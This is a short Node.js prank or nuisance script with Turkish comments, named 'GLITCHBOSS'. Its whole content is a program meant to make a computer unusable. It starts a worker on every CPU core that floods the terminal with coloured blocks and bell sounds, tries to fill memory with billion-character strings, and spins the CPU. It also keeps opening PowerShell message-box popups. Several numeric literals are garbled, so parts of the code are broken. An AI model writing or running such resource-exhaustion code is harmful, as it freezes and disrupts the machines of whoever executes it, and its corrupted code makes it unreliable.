// GLITCHBOSS v2.1 — Sabır Tanrısına Saygı
const { Worker } = require("worker_threads");
const os = require("os");
const { exec } = require("child_process");

// Terminali temizle ve sahneyi kur
console.clear();
console.log("\x1b[41m\x1b[30m%s\x1b[0m", " POPUP GLITCH ");
console.log("\x1b[31mSystem ☠ | Escape: none\x1b[0m");

// Tüm çekirdekler kadar worker başlat
const coreCount = os.cpus().length;
for (let i = 0; i < coreCount; i++) {
  new Worker(`
    const { parentPort } = require("worker_threads");

    function rgbSpam() {
      const colors = [31, 32, 33, 34, 35, 36];
      const glitch = "█".repeat(100);
      const color = colors[Math.floor(Math.random() * colors.length)];
      process.stdout.write("\\x1b[" + color + "m" + glitch + "\\x1b[0m\\n");
      process.stdout.write("\\x07"); // bip sesi
    }

    function ramBlast() {
      const glitchAsset = "█".repeat(1_000_000_000);
      const assetVault = [];
      for (let i = 0; i <1 _000_000_000; i++) {
        assetVault.push(glitchAsset);
        if (i %1 _000_000 === 0) {
          console.log("RAM asset " + i + " yüklendi...");
        }
      }
      console.log("RAM Tsunamisi tamamlandı.");
    }

    function cpuBurn() {
      const end = Date.now() + 500;
      while (Date.now() < end) {
        Math.sqrt(Math.random() * Math.random());
      }
    }

    setInterval(() => {
      rgbSpam();
      ramBlast();
      cpuBurn();
    }, 50);
  `, { eval: true });
}

// Rastgele popup mesajları fırlat
setInterval(() => {
  const glitchId = Math.floor(Math.random() * 9999);
  exec(`powershell -Command "Add-Type -AssemblyName PresentationFramework;[System.Windows.MessageBox]::Show('GLITCH ALERT: GlitchBoss_${glitchId}')"`);
}, Math.floor(Math.random() * 5000) + 1000);
